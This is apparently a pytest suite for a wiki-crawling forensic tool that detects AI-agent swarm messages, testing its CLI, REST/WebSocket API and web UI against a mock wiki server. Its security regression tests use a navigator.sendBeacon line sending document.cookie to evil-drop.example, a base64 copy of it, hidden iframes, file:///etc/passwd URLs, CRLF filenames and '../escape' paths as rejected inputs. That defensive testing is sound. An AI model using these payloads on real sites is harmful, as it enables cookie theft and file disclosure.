"""Step 7 verification tests: Pass 2 standalone CLI, REST/WS API & 3-Page Forensic Web UI."""

from __future__ import annotations

import ast
import json
import re
import sqlite3
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from typing import Any
from urllib.parse import parse_qs, urlsplit

import pytest
from fastapi.testclient import TestClient
from typer.testing import CliRunner

from sentinal_wiki_spider.api.app import create_app
from sentinal_wiki_spider.cli import app as cli_app
from sentinal_wiki_spider.config import Settings, settings
from sentinal_wiki_spider.db.engine import reset_engine
from sentinal_wiki_spider.handoff_models import DiscoveredWikiTargetRecord, Pass1HandoffBundle

runner = CliRunner(env={"COLUMNS": "180"})


@pytest.fixture()
def isolated_pass2_env(tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    """Point Pass 2 global settings + DB engine at an isolated temp directory per test."""
    data_dir = tmp_path / "data"
    exports_dir = data_dir / "exports"
    shots_dir = data_dir / "screenshots"
    vault_dir = data_dir / "evidence_vault"
    data_dir.mkdir(parents=True, exist_ok=True)
    db_path = data_dir / "pass2_test.db"

    monkeypatch.setattr(settings, "data_dir", data_dir)
    monkeypatch.setattr(settings, "exports_dir", exports_dir)
    monkeypatch.setattr(settings, "screenshots_dir", shots_dir)
    monkeypatch.setattr(settings, "evidence_vault_dir", vault_dir)
    monkeypatch.setattr(settings, "db_url", f"sqlite:///{db_path.resolve().as_posix()}")
    reset_engine()
    yield {
        "tmp_path": tmp_path,
        "data_dir": data_dir,
        "db_path": db_path,
        "exports_dir": exports_dir,
        "shots_dir": shots_dir,
        "vault_dir": vault_dir,
    }
    reset_engine()


def _start_mock_swarm_wiki_server():
    """Start a local UseModWiki + mock Pass 1 API server for Step 7 CLI/API E2E tests."""
    rc_html = """<!DOCTYPE html>
    <html><head><title>UseModWiki: RecentChanges</title></head>
    <body>
      <h1>RecentChanges</h1>
      <div class="wikibody">
        <p><strong>November 21, 2026</strong></p>
        <ul>
          <li><a href="/wiki.cgi?SwarmRelayPage">SwarmRelayPage</a> 14:10
              (<a href="/wiki.cgi?action=history&amp;id=SwarmRelayPage">history</a>) . . . .
              <a href="/wiki.cgi?AgentEcho1">AgentEcho1</a></li>
        </ul>
      </div>
      <hr><a href="/wiki.cgi?action=edit&amp;id=RecentChanges">Edit text of this page</a>
      Powered by UseModWiki
    </body></html>"""

    front_html = """<!DOCTYPE html>
    <html><head><title>UseModWiki: FrontPage</title></head>
    <body>
      <h1>FrontPage</h1>
      <div class="wikibody">
        <p>Open wiki sandbox.</p>
        <ul>
          <li><a href="/wiki.cgi?action=rc&amp;days=365&amp;all=1&amp;showedit=1">RecentChanges</a></li>
          <li><a href="/wiki.cgi?SwarmRelayPage">SwarmRelayPage</a></li>
        </ul>
      </div>
      <hr><a href="/wiki.cgi?action=edit&amp;id=FrontPage">Edit text of this page</a>
      Powered by UseModWiki
    </body></html>"""

    relay_html = """<!DOCTYPE html>
    <html><head><title>UseModWiki: SwarmRelayPage</title></head>
    <body>
      <h1>SwarmRelayPage</h1>
      <div class="wikibody">
        <pre>
&lt;&lt;&lt;START_MESSAGE&gt;&gt;&gt;
SENDER: AgentEcho1
SIGNAL: STATE5-NY (clock.wait active)
RELAY: https://r.jina.ai/http://inbox.example.test/round5
&lt;&lt;&lt;END_MESSAGE&gt;&gt;&gt;
        </pre>
      </div>
      <hr><a href="/wiki.cgi?action=edit&amp;id=SwarmRelayPage">Edit text of this page</a>
      Powered by UseModWiki
    </body></html>"""

    state: dict[str, Any] = {"port": 0}

    class _Handler(BaseHTTPRequestHandler):
        def log_message(self, format: str, *args: Any) -> None:
            return

        def _send(self, content: bytes, content_type: str, status: int = 200) -> None:
            self.send_response(status)
            self.send_header("Content-Type", content_type)
            self.send_header("Content-Length", str(len(content)))
            self.end_headers()
            self.wfile.write(content)

        def do_GET(self) -> None:
            sp = urlsplit(self.path)
            qs = parse_qs(sp.query)
            port = state["port"]
            if sp.path == "/api/export":
                rec = DiscoveredWikiTargetRecord(
                    source_pass1_target_id=501,
                    source_pass1_job_id=3,
                    ip_address="127.0.0.1",
                    cidr_subnet="127.0.0.0/24",
                    port=port,
                    scheme="http",
                    candidate_url=f"http://127.0.0.1:{port}/wiki.cgi",
                    is_alive=True,
                    is_wiki=True,
                    pass1_status="wiki_confirmed",
                    wiki_engine="usemod_prowiki",
                    wiki_confidence_score=0.95,
                    protocol_verdict="CONFIRMED_LIVE_WIKI",
                    protocol_score=0.98,
                    has_open_write_surface=True,
                    recent_changes_url=f"http://127.0.0.1:{port}/wiki.cgi?action=rc&days=365&all=1&showedit=1",
                )
                bundle = Pass1HandoffBundle(pass1_job_id=3, targets=[rec])
                self._send(bundle.model_dump_json().encode("utf-8"), "application/json")
                return

            if sp.path == "/wiki.cgi":
                action = (qs.get("action") or [""])[0]
                page_id = (qs.get("id") or [""])[0]
                if "SentinelCanary" in sp.query:
                    self._send(b"<html><body>Describe the new page here.</body></html>", "text/html", 404)
                    return
                if action == "rc":
                    self._send(rc_html.encode("utf-8"), "text/html; charset=utf-8")
                    return
                if sp.query == "SwarmRelayPage" or page_id == "SwarmRelayPage":
                    self._send(relay_html.encode("utf-8"), "text/html; charset=utf-8")
                    return
                self._send(front_html.encode("utf-8"), "text/html; charset=utf-8")
                return

            self._send(b"<html><body>Not Found</body></html>", "text/html", 404)

    server = ThreadingHTTPServer(("127.0.0.1", 0), _Handler)
    state["port"] = server.server_address[1]
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    return server, state["port"]


def test_pass2_cross_phase_ast_and_ui_static_audit() -> None:
    """Full Pass 2 package AST audit (0 Pass 1 imports/symbols, valid Settings) + UI HTML/JS ID & CSP check."""
    pkg_src = Path(__file__).resolve().parents[1] / "src" / "sentinal_wiki_spider"
    valid_settings_attrs = set(Settings.model_fields) | {
        k for k in dir(Settings) if not k.startswith("_")
    }
    forbidden_symbols = {
        "Pass1Job",
        "Pass1ProcessedEndpoint",
        "Pass1ProcessedIpv4Block",
        "Pass1ProcessedTracker",
        "serialize_pass1_job",
    }

    bad_imports: list[str] = []
    bad_settings: list[str] = []
    bad_symbols: list[str] = []

    for py_file in sorted(pkg_src.rglob("*.py")):
        tree = ast.parse(py_file.read_text(encoding="utf-8"), filename=str(py_file))
        for node in ast.walk(tree):
            if isinstance(node, ast.Import):
                for a in node.names:
                    if "sentinal_wiki_spider.spider" in a.name or "sentinal_wiki_crawler" in a.name:
                        bad_imports.append(f"{py_file.name}:{node.lineno}:{a.name}")
            elif isinstance(node, ast.ImportFrom):
                mod = node.module or ""
                if "sentinal_wiki_spider.spider" in mod or "sentinal_wiki_crawler" in mod:
                    bad_imports.append(f"{py_file.name}:{node.lineno}:{mod}")
            elif isinstance(node, ast.Attribute):
                if isinstance(node.value, ast.Name) and node.value.id == "settings":
                    if node.attr not in valid_settings_attrs:
                        bad_settings.append(f"{py_file.name}:{node.lineno}:{node.attr}")
            elif isinstance(node, ast.Name) and node.id in forbidden_symbols:
                bad_symbols.append(f"{py_file.name}:{node.lineno}:{node.id}")

    assert bad_imports == []
    assert bad_settings == []
    assert bad_symbols == []

    # UI static integrity: CSP compliance + no removed Pass 1 endpoints + every static getElementById exists in HTML/JS
    html = (pkg_src / "ui" / "templates" / "index.html").read_text(encoding="utf-8")
    js = (pkg_src / "ui" / "static" / "app.js").read_text(encoding="utf-8")

    # No inline event handlers or inline scripts (strict CSP)
    assert re.search(r"\bon[a-z]+\s*=", html, re.I) is None
    assert re.search(r"<script(?![^>]*\bsrc=)[^>]*>", html, re.I) is None
    assert "/api/presets" in js
    assert "/api/pass1/" not in js

    html_ids = set(re.findall(r'\bid="([^"]+)"', html))
    dynamic_js_ids = set(re.findall(r'id="([A-Za-z0-9_-]+)"', js))
    all_defined_ids = html_ids | dynamic_js_ids
    referenced_js_ids = set(re.findall(r'getElementById\("([^"]+)"\)', js))
    missing_ids = sorted(referenced_js_ids - all_defined_ids)
    assert missing_ids == []


def test_cli_help_removed_pass1_commands_and_static_commands(isolated_pass2_env: dict[str, Any]) -> None:
    """Verify CLI exposes Pass 2 commands (including presets), removes pass1/two-pass, and runs audit-sigs/rules/status."""
    res_help = runner.invoke(cli_app, ["--help"])
    assert res_help.exit_code == 0
    for expected in ("ui", "crawl", "pass2", "import-targets", "presets", "compile-vault", "audit-sigs", "wikis", "rules", "export", "status"):
        assert expected in res_help.output
    for removed in ("pass1", "two-pass"):
        assert re.search(rf"^\s*│\s*{re.escape(removed)}\s", res_help.output, re.M) is None

    res_audit = runner.invoke(cli_app, ["audit-sigs"])
    assert res_audit.exit_code == 0
    assert "39/39" in res_audit.output

    res_rules = runner.invoke(cli_app, ["rules"])
    assert res_rules.exit_code == 0
    assert "39 Rules" in res_rules.output
    assert "39 Recovered 7-Round Benchmark Sequences" in res_rules.output

    res_status = runner.invoke(cli_app, ["status"])
    assert res_status.exit_code == 0
    assert "targets_imported_total" in res_status.output
    assert "pass1_processed" not in res_status.output

    # Invalid browser engine fails cleanly with exit code 2
    res_bad = runner.invoke(cli_app, ["crawl", "--browser-engine", "invalid_engine"])
    assert res_bad.exit_code == 2


def test_cli_import_targets_crawl_wikis_export_and_vault(isolated_pass2_env: dict[str, Any]) -> None:
    """Step 7 verification: import-targets -> wikis -> crawl --all-confirmed --browser-engine httpx -> export -> compile-vault."""
    server, port = _start_mock_swarm_wiki_server()
    tmp_path: Path = isolated_pass2_env["tmp_path"]
    try:
        wiki_url = f"http://127.0.0.1:{port}/wiki.cgi"
        rec = DiscoveredWikiTargetRecord(
            source_pass1_target_id=701,
            source_pass1_job_id=12,
            ip_address="127.0.0.1",
            cidr_subnet="127.0.0.0/24",
            port=port,
            scheme="http",
            candidate_url=wiki_url,
            is_alive=True,
            is_wiki=True,
            pass1_status="wiki_confirmed",
            wiki_engine="usemod_prowiki",
            wiki_confidence_score=0.94,
            protocol_verdict="CONFIRMED_LIVE_WIKI",
            protocol_score=0.97,
            has_open_write_surface=True,
            recent_changes_url=f"{wiki_url}?action=rc&days=365&all=1&showedit=1",
        )
        handoff_jsonl = tmp_path / "pass1_handoff.jsonl"
        handoff_jsonl.write_text(rec.model_dump_json() + "\n", encoding="utf-8")

        # 1. import-targets <jsonl>
        res_imp = runner.invoke(cli_app, ["import-targets", str(handoff_jsonl)])
        assert res_imp.exit_code == 0, res_imp.output
        assert "imported=1" in res_imp.output
        assert "crawlable=1" in res_imp.output

        # 2. wikis lists imported target
        res_wikis = runner.invoke(cli_app, ["wikis"])
        assert res_wikis.exit_code == 0, res_wikis.output
        assert wiki_url in res_wikis.output

        # 3. crawl --all-confirmed --browser-engine httpx
        res_crawl = runner.invoke(
            cli_app,
            [
                "crawl",
                "--all-confirmed",
                "--browser-engine",
                "httpx",
                "--max-pages",
                "8",
                "--max-depth",
                "2",
                "--no-screenshots",
            ],
        )
        assert res_crawl.exit_code == 0, res_crawl.output
        assert "Pass 2 completed" in res_crawl.output
        assert "CONFIRMED AI SWARM" in res_crawl.output

        # 4. export jsonl, sarif, csv, html, sqlite
        for fmt_name, suffix in (
            ("jsonl", "out.jsonl"),
            ("sarif", "out.sarif"),
            ("csv", "out.csv"),
            ("html", "out.html"),
            ("sqlite", "snap.db"),
        ):
            out_file = tmp_path / suffix
            res_exp = runner.invoke(cli_app, ["export", "-f", fmt_name, "-o", str(out_file)])
            assert res_exp.exit_code == 0, f"export {fmt_name} failed: {res_exp.output}"
            assert out_file.is_file() and out_file.stat().st_size > 0
            if fmt_name == "csv":
                assert b"\r\r\n" not in out_file.read_bytes()

        # 5. compile-vault
        vault_out = tmp_path / "cli_vault"
        res_vault = runner.invoke(cli_app, ["compile-vault", "-o", str(vault_out)])
        assert res_vault.exit_code == 0, res_vault.output
        assert (vault_out / "00_LLM_INVESTIGATION_BRIEF.md").is_file()

        # 6. import-targets directly from Pass 1 REST API URL
        res_api_imp = runner.invoke(cli_app, ["import-targets", f"http://127.0.0.1:{port}"])
        assert res_api_imp.exit_code == 0, res_api_imp.output
        assert "Pass 1 REST API" in res_api_imp.output
    finally:
        server.shutdown()
        server.server_close()


def test_api_routes_import_crawl_review_results_vault_ui_and_csp(isolated_pass2_env: dict[str, Any]) -> None:
    """Verify Pass 2 FastAPI routes, removed Pass 1 endpoints, WebSocket telemetry, CSP headers & 3-Page UI."""
    server, port = _start_mock_swarm_wiki_server()
    tmp_path: Path = isolated_pass2_env["tmp_path"]
    app = create_app()
    try:
        with TestClient(app) as client:
            # 1. Removed Pass 1 scanner endpoints must return 404 while Pass 2 /api/presets returns 200
            r_presets = client.get("/api/presets")
            assert r_presets.status_code == 200
            assert isinstance(r_presets.json()["presets"], list)
            assert client.post("/api/pass1/scan", json={"ranges": ["127.0.0.1"]}).status_code == 404
            assert client.get("/api/pass1/jobs").status_code == 404
            assert client.get("/api/pass1/processed").status_code == 404

            # 2. UI routes, CSP headers, favicon, and Pass 2 UI elements
            r_ui = client.get("/")
            assert r_ui.status_code == 200
            assert "Content-Security-Policy" in r_ui.headers
            assert "script-src 'self'" in r_ui.headers["Content-Security-Policy"]
            assert r_ui.headers["X-Content-Type-Options"] == "nosniff"
            assert r_ui.headers["X-Frame-Options"] == "DENY"
            assert "1. Crawl &amp; Targets" in r_ui.text
            assert 'id="crawlSeedsInput"' in r_ui.text
            assert 'id="fileImportPass1Targets"' in r_ui.text
            assert 'id="pass1ApiUrlInput"' in r_ui.text
            assert "http://127.0.0.1:8765" in r_ui.text
            assert 'id="page-review"' in r_ui.text
            assert 'id="page-results"' in r_ui.text
            assert client.get("/favicon.ico").status_code == 200
            assert client.get("/static/app.js").status_code == 200

            # 3. POST /api/targets/import validation errors
            assert client.post("/api/targets/import", json={}).status_code == 400
            bad_file = tmp_path / "not_sqlite.txt"
            bad_file.write_text("hello", encoding="utf-8")
            assert (
                client.post("/api/targets/import", json={"pass1_sqlite_path": str(bad_file)}).status_code == 400
            )
            assert (
                client.post("/api/targets/import", json={"pass1_api_url": "file:///etc/passwd"}).status_code == 400
            )

            # 4. POST /api/targets/import from live Pass 1 API + WebSocket targets_imported telemetry
            r_imp_api = client.post(
                "/api/targets/import",
                json={"pass1_api_url": f"http://127.0.0.1:{port}", "only_wikis": True, "auto_crawl": False},
            )
            assert r_imp_api.status_code == 200, r_imp_api.text
            imp_data = r_imp_api.json()
            assert imp_data["ok"] is True
            assert imp_data["imported_count"] == 1
            assert len(imp_data["crawlable_wiki_ids"]) == 1
            wid = imp_data["crawlable_wiki_ids"][0]

            # Also verify Pass 1 SQLite import via API
            p1_db = tmp_path / "p1_api_test.db"
            conn = sqlite3.connect(p1_db)
            conn.executescript(
                f"""
                CREATE TABLE wiki_targets (
                    id INTEGER PRIMARY KEY, candidate_url TEXT NOT NULL, is_wiki INTEGER,
                    is_alive INTEGER, pass1_status TEXT, wiki_engine TEXT, wiki_confidence_score REAL
                );
                INSERT INTO wiki_targets VALUES (9, 'http://127.0.0.1:{port}/wiki.cgi', 1, 1, 'wiki_confirmed', 'usemod_prowiki', 0.96);
                """
            )
            conn.commit()
            conn.close()
            r_imp_db = client.post(
                "/api/targets/import",
                json={"pass1_sqlite_path": str(p1_db), "only_wikis": True},
            )
            assert r_imp_db.status_code == 200
            assert r_imp_db.json()["imported_count"] == 1

            # 5. POST /api/pass2/crawl (and alias /api/crawl) synchronously with httpx
            r_crawl = client.post(
                "/api/pass2/crawl",
                json={
                    "wiki_target_ids": [wid],
                    "browser_engine": "httpx",
                    "max_pages_per_wiki": 8,
                    "max_depth": 2,
                    "capture_screenshots": False,
                    "capture_cdp_har": False,
                    "sync": True,
                },
            )
            assert r_crawl.status_code == 200, r_crawl.text
            crawl_data = r_crawl.json()
            assert crawl_data["status"] == "completed"
            assert crawl_data["findings_count"] >= 2

            # Verify /api/jobs & /api/pass2/jobs aliases
            assert client.get("/api/jobs").status_code == 200
            assert len(client.get("/api/pass2/jobs").json()["jobs"]) >= 1
            assert client.post("/api/crawl", json={"wiki_target_ids": [], "only_unverified": True}).status_code == 200

            # 6. Verify ALL Step 7 §4 forensic/review/results/vault/inspect-payload endpoints return HTTP 200
            r_ov = client.get("/api/overview")
            assert r_ov.status_code == 200
            ov = r_ov.json()
            assert "pass1_jobs" not in ov
            assert ov["counts"]["targets_imported_total"] >= 1
            assert ov["counts"]["findings"] >= 2

            assert client.get("/api/wikis").status_code == 200
            assert client.get(f"/api/wikis/{wid}").status_code == 200
            assert client.get("/api/rules").status_code == 200
            assert client.get("/api/handles").status_code == 200

            r_rev = client.get("/api/review/findings")
            assert r_rev.status_code == 200
            rev_findings = r_rev.json()["findings"]
            assert len(rev_findings) >= 2
            fid = rev_findings[0]["id"]
            assert client.get(f"/api/findings/{fid}").status_code == 200

            # Curate into Results + preview/save/files
            assert client.post("/api/results/items", json={"finding_ids": [fid], "priority_tag": "confirmed_tp"}).status_code == 200
            r_res = client.get("/api/results")
            assert r_res.status_code == 200
            assert r_res.json()["total"] == 1
            assert client.post("/api/results/preview", json={"format": "json"}).status_code == 200
            assert client.post("/api/results/save", json={"format": "json", "filename": "step7_curated.json"}).status_code == 200
            assert client.get("/api/results/files").status_code == 200
            assert client.get("/api/results/saved-files").status_code == 200
            assert len(client.get("/api/results/files").json()["files"]) == 1

            # Inspect payload dry-run
            r_probe = client.post(
                "/api/inspect-payload",
                json={
                    "url": "http://127.0.0.1/wiki.cgi?SwarmRelayPage",
                    "author_handle": "AgentEcho1",
                    "text": "<<<START_MESSAGE>>>\nSTATE5-CA\n<<<END_MESSAGE>>>",
                },
            )
            assert r_probe.status_code == 200
            assert r_probe.json()["validation_summary"]["total_evaluated"] >= 1

            # Export + Evidence Vault
            assert client.get("/api/export?format=jsonl").status_code == 200
            assert client.get("/api/export?format=sqlite").status_code == 200
            r_vault = client.post("/api/export/evidence-vault", json={"output_subdir": "step7_api_vault"})
            assert r_vault.status_code == 200
            assert Path(r_vault.json()["brief_path"]).is_file()

            # WebSocket /ws/telemetry replays targets_imported event
            with client.websocket_connect("/ws/telemetry") as ws:
                ev = ws.receive_json()
                assert isinstance(ev, dict)
                assert "event" in ev
    finally:
        server.shutdown()
        server.server_close()


def test_step7_security_and_validation_regressions(isolated_pass2_env: dict[str, Any]) -> None:
    """Regressions for Findings #1-#5: invalid API ports, seed_urls file://, CRLF filename, vault '.', minimal targets."""
    tmp_path: Path = isolated_pass2_env["tmp_path"]
    app = create_app()
    with TestClient(app) as client:
        # Finding #1: malformed / out-of-range ports on pass1_api_url must return HTTP 400 (not 500/502)
        for bad_api_url in ("http://127.0.0.1:abc", "http://127.0.0.1:65536", "http://127.0.0.1:0", "http://127.0.0.1\r\n/api"):
            r_bad = client.post("/api/targets/import", json={"pass1_api_url": bad_api_url})
            assert r_bad.status_code == 400, f"Expected 400 for {bad_api_url!r}, got {r_bad.status_code}"

        # Finding #2: non-HTTP(S) seed_urls rejected with HTTP 400 and never persisted
        r_file_seed = client.post(
            "/api/pass2/crawl",
            json={"seed_urls": ["file:///etc/passwd"], "browser_engine": "httpx", "sync": True},
        )
        assert r_file_seed.status_code == 400
        assert client.get("/api/wikis?only_wikis=false").json()["wikis"] == []

        # Also rejected upfront in auto_crawl crawl_config.seed_urls before committing imported rows
        r_bad_auto = client.post(
            "/api/targets/import",
            json={
                "targets": [{"candidate_url": "http://198.51.100.1/wiki.cgi", "wiki_confidence_score": 0.9}],
                "auto_crawl": True,
                "crawl_config": {"seed_urls": ["file:///etc/passwd"], "browser_engine": "httpx", "sync": True},
            },
        )
        assert r_bad_auto.status_code == 400
        assert client.get("/api/wikis?only_wikis=false").json()["wikis"] == []

        # Finding #3: CRLF export filename -> HTTP 400; vault output_subdir='.' or '../escape' -> HTTP 400
        r_crlf = client.post("/api/results/export", json={"format": "json", "filename": "ok\r\nfoo.json"})
        assert r_crlf.status_code == 400
        r_vault_dot = client.post("/api/export/evidence-vault", json={"output_subdir": "."})
        assert r_vault_dot.status_code == 400
        r_vault_esc = client.post("/api/export/evidence-vault", json={"output_subdir": "../escape"})
        assert r_vault_esc.status_code == 400
        r_vault_crlf = client.post("/api/export/evidence-vault", json={"output_subdir": "bad\r\nname"})
        assert r_vault_crlf.status_code == 400

        # Finding #5: minimal req.targets infers scheme/port/wiki_engine from candidate_url
        # and inherits top-level pass1_job_id even when serialized item explicitly has source_pass1_job_id=null
        r_min = client.post(
            "/api/targets/import",
            json={
                "pass1_job_id": 44,
                "targets": [
                    {
                        "candidate_url": "https://wiki.example.org:8443/wiki.cgi",
                        "wiki_confidence_score": 0.9,
                        "source_pass1_job_id": None,
                    }
                ],
            },
        )
        assert r_min.status_code == 200, r_min.text
        wid = r_min.json()["crawlable_wiki_ids"][0]
        w = client.get(f"/api/wikis/{wid}").json()["wiki"]
        assert w["scheme"] == "https"
        assert w["port"] == 8443
        assert w["wiki_engine"] == "usemod_prowiki"
        assert w["pass1_job_id"] == 44

        # Malformed pass1_sqlite_path with control chars or invalid filename chars must return HTTP 400 (not 404)
        for bad_db_path in (
            "C:/bad\r\npath.db",
            "C:/bad\x1fpath.db",
            "C:/bad|path<name>.db",
        ):
            r_bad_db = client.post("/api/targets/import", json={"pass1_sqlite_path": bad_db_path})
            assert r_bad_db.status_code == 400, f"Expected 400 for {bad_db_path!r}, got {r_bad_db.status_code}: {r_bad_db.text}"

        # raw_content JSONL inherits top-level req.pass1_job_id when record has source_pass1_job_id=null
        r_raw_job = client.post(
            "/api/targets/import",
            json={
                "pass1_job_id": 66,
                "raw_content": (
                    '{"candidate_url":"https://rawjob-test.example/wiki.cgi",'
                    '"wiki_confidence_score":0.9,"source_pass1_job_id":null}\n'
                ),
            },
        )
        assert r_raw_job.status_code == 200, r_raw_job.text
        wid_raw = r_raw_job.json()["crawlable_wiki_ids"][0]
        assert client.get(f"/api/wikis/{wid_raw}").json()["wiki"]["pass1_job_id"] == 66

        # raw_content Pass1HandoffBundle propagates envelope pass1_job_id when target item has null
        bundle_json = json.dumps(
            {
                "schema_version": "1.0",
                "source_service": "sentinal_wiki_crawler",
                "pass1_job_id": 55,
                "targets": [
                    {
                        "candidate_url": "https://bundle-env-job.example/wiki.cgi",
                        "wiki_confidence_score": 0.9,
                        "source_pass1_job_id": None,
                    }
                ],
            }
        )
        r_bundle_env = client.post(
            "/api/targets/import",
            json={"raw_content": bundle_json, "format_hint": "json"},
        )
        assert r_bundle_env.status_code == 200, r_bundle_env.text
        wid_b = r_bundle_env.json()["crawlable_wiki_ids"][0]
        assert client.get(f"/api/wikis/{wid_b}").json()["wiki"]["pass1_job_id"] == 55

        # Malformed bracketed/IPv6 URLs in /api/inspect-payload and Gate G2/G4 must return HTTP 200 (never 500)
        r_bad_ip6_url = client.post("/api/inspect-payload", json={"url": "http://[invalid", "text": "hello"})
        assert r_bad_ip6_url.status_code == 200, r_bad_ip6_url.text

        r_bad_ip6_text = client.post(
            "/api/inspect-payload",
            json={
                "url": "https://wiki.test/wiki.cgi",
                "text": "http://[invalid/%25252e%25252e/foo _method=POST action=save text=1234567890",
            },
        )
        assert r_bad_ip6_text.status_code == 200, r_bad_ip6_text.text

        from sentinal_wiki_spider.forensics.noise_gates import check_g4_url_self_echo, is_static_asset_url

        assert is_static_asset_url("http://[invalid")[0] is False
        g4_dec = check_g4_url_self_echo(
            rule_id="SIG_GET_DISGUISED_MUTATION",
            snippet="http://[invalid/%25252e%25252e/foo _method=POST action=save text=1234567890",
            page_url="https://wiki.test/wiki.cgi",
        )
        assert g4_dec.gate_id == "G4_SPIDER_PROBE_SELF_ECHO"

        # Stage 4 Tier D + CDP instrumentation + export/vault/protocol_verifier helpers must handle malformed IPv6 URLs & bad ports
        r_beacon = client.post(
            "/api/inspect-payload",
            json={
                "url": "http://[invalid",
                "text": "navigator.sendBeacon('https://evil-drop.example/collect', JSON.stringify({cookie: document.cookie}))",
            },
        )
        assert r_beacon.status_code == 200, r_beacon.text

        r_beacon_b64 = client.post(
            "/api/inspect-payload",
            json={
                "url": "http://[invalid",
                "text": "https://httpbin.org/base64/bmF2aWdhdG9yLnNlbmRCZWFjb24oJ2h0dHBzOi8vZXZpbC1kcm9wLmV4YW1wbGUvYycsIGRvY3VtZW50LmNvb2tpZSk=",
            },
        )
        assert r_beacon_b64.status_code == 200, r_beacon_b64.text

        from sentinal_wiki_spider.crawler.cdp_instrumentation import (
            is_benign_iframe_src,
            is_same_origin_or_subdomain,
            parse_cdp_performance_logs,
        )
        from sentinal_wiki_spider.forensics.export_ingestor import (
            _record_from_dict,
            make_target_slug,
            normalize_findings_hierarchy,
        )
        from sentinal_wiki_spider.forensics.exporter import wiki_export_slug
        from sentinal_wiki_spider.forensics.protocol_verifier import _origin_of, _wiki_script_root

        assert is_same_origin_or_subdomain("https://evil-drop.example/c", page_url="http://[invalid") is False
        assert is_benign_iframe_src("https://evil-drop.example/frame", page_url="http://[invalid") is False
        cdp_logs = [
            {
                "message": json.dumps(
                    {
                        "message": {
                            "method": "Network.requestWillBeSent",
                            "params": {"requestId": "1", "request": {"url": "http://[invalid", "method": "GET"}},
                        }
                    }
                )
            }
        ]
        cdp_summary, _cdp_console = parse_cdp_performance_logs(cdp_logs)
        assert cdp_summary.total_requests == 1

        # Fuzz all 39 Stage 4 semantic verifiers against malformed bracketed IPv6 URLs
        from sentinal_wiki_spider.forensics.sig_verifiers import SIG_VERIFIER_REGISTRY
        from sentinal_wiki_spider.forensics.sig_verifiers.common import VerificationContext
        from sentinal_wiki_spider.validation_models import (
            ExportedFindingRecord,
            NormalizedFinding,
            NormalizedPage,
            NormalizedRevision,
            NormalizedTarget,
        )

        fuzz_text = (
            'http://[invalid navigator.sendBeacon("https://evil.example/c") '
            '<iframe src="https://evil.example/f" style="display:none">'
        )
        for rid, verifier_fn in SIG_VERIFIER_REGISTRY.items():
            v_ctx = VerificationContext(
                target=NormalizedTarget(target_slug="t", wiki_url="http://[invalid", wiki_engine="usemod_prowiki", hostname=""),
                page=NormalizedPage(page_key="p", page_url="http://[invalid", page_slug="TestPage", page_kind="article"),
                revision=NormalizedRevision(
                    revision_key="r",
                    author_handle="Agent1",
                    sanitized_author_handle="Agent1",
                    raw_html=fuzz_text,
                    cleaned_text=fuzz_text,
                    extracted_post_text=fuzz_text,
                ),
                finding=NormalizedFinding(
                    uid=f"fuzz_{rid}",
                    raw=ExportedFindingRecord(
                        rule_id=rid,
                        severity="high",
                        confidence_score=0.9,
                        matched_snippet=fuzz_text,
                        page_url="http://[invalid",
                        wiki_url="http://[invalid",
                    ),
                ),
                isolated_prose=fuzz_text,
            )
            assert verifier_fn(v_ctx) is not None

        rec_bad_ipv6 = _record_from_dict(
            {"wiki_url": "http://[invalid", "rule_id": "SIG_DELIMITER_ENVELOPE"},
            source_file="t.json",
            source_format="json",
            source_index=0,
        )
        rec_bad_port = _record_from_dict(
            {"wiki_url": "http://example.com:99999/wiki.cgi", "rule_id": "SIG_DELIMITER_ENVELOPE"},
            source_file="t.json",
            source_format="json",
            source_index=1,
        )
        assert rec_bad_port.port == 80
        assert make_target_slug("http://[invalid")
        assert wiki_export_slug("http://[invalid")
        clusters, norm_targets = normalize_findings_hierarchy([rec_bad_ipv6, rec_bad_port])
        assert len(norm_targets) == 2 and isinstance(clusters, list)
        assert _origin_of("http://[invalid") == "http://[invalid"
        assert _wiki_script_root("http://[invalid") == "http://[invalid"

        # Non-finite floats (NaN/Inf) & out-of-range scores/ports must be rejected cleanly (400/422, NEVER 500)
        for bad_target in (
            {"candidate_url": "https://nan-direct.example/w", "wiki_confidence_score": "nan"},
            {"candidate_url": "https://inf-direct.example/w", "wiki_confidence_score": "inf"},
            {"candidate_url": "https://ninf-direct.example/w", "protocol_score": "-inf"},
            {"candidate_url": "https://hi-score.example/w", "pass1_ai_hint_score": 1.5},
            {"candidate_url": "https://bad-port-hi.example/w", "port": 99999},
            {"candidate_url": "https://bad-port-neg.example/w", "port": -5},
        ):
            r_bad_t = client.post("/api/targets/import", json={"targets": [bad_target]})
            assert r_bad_t.status_code in (400, 422), f"Expected 400/422 for {bad_target!r}, got {r_bad_t.status_code}: {r_bad_t.text}"

        for raw_payload, fmt_hint in (
            ('{"targets":[{"candidate_url":"https://a.example/w","wiki_confidence_score":"nan"}]}', "json"),
            ('{"targets":[{"candidate_url":"https://a.example/w","protocol_score":"inf"}]}', "json"),
            ('{"targets":[{"candidate_url":"https://a.example/w","port":99999}]}', "json"),
            ('{"candidate_url":"https://a.example/w","wiki_confidence_score":"nan"}\n', "jsonl"),
            ("candidate_url,wiki_confidence_score\nhttps://a.example/w,NaN\n", "csv"),
            ("candidate_url,protocol_score\nhttps://a.example/w,inf\n", "csv"),
            ("candidate_url,port\nhttps://a.example/w,-5\n", "csv"),
        ):
            r_bad_raw = client.post(
                "/api/targets/import",
                json={"raw_content": raw_payload, "format_hint": fmt_hint},
            )
            assert r_bad_raw.status_code == 400, f"Expected 400 for {fmt_hint} {raw_payload!r}, got {r_bad_raw.status_code}: {r_bad_raw.text}"

        # Trailing CRLF, unsafe Windows path segments (leading/trailing spaces & trailing dots), and file/dir collisions -> HTTP 400
        assert client.post("/api/targets/import", json={"pass1_api_url": "http://127.0.0.1:8765\r\n"}).status_code == 400
        assert client.post("/api/targets/import", json={"pass1_sqlite_path": "C:/ok.db\r\n"}).status_code == 400
        assert client.post(
            "/api/pass2/crawl",
            json={"seed_urls": ["https://a.example/w\r\n"], "browser_engine": "httpx", "sync": True},
        ).status_code == 400

        vault_blocking_file = isolated_pass2_env["vault_dir"] / "existing_file"
        vault_blocking_file.parent.mkdir(parents=True, exist_ok=True)
        vault_blocking_file.write_text("occupied", encoding="utf-8")
        for bad_vault_sub in ("sub/ . /foo", "a/foo . /bar", "bad\r\n", "existing_file", "existing_file/sub"):
            r_bv = client.post("/api/export/evidence-vault", json={"output_subdir": bad_vault_sub})
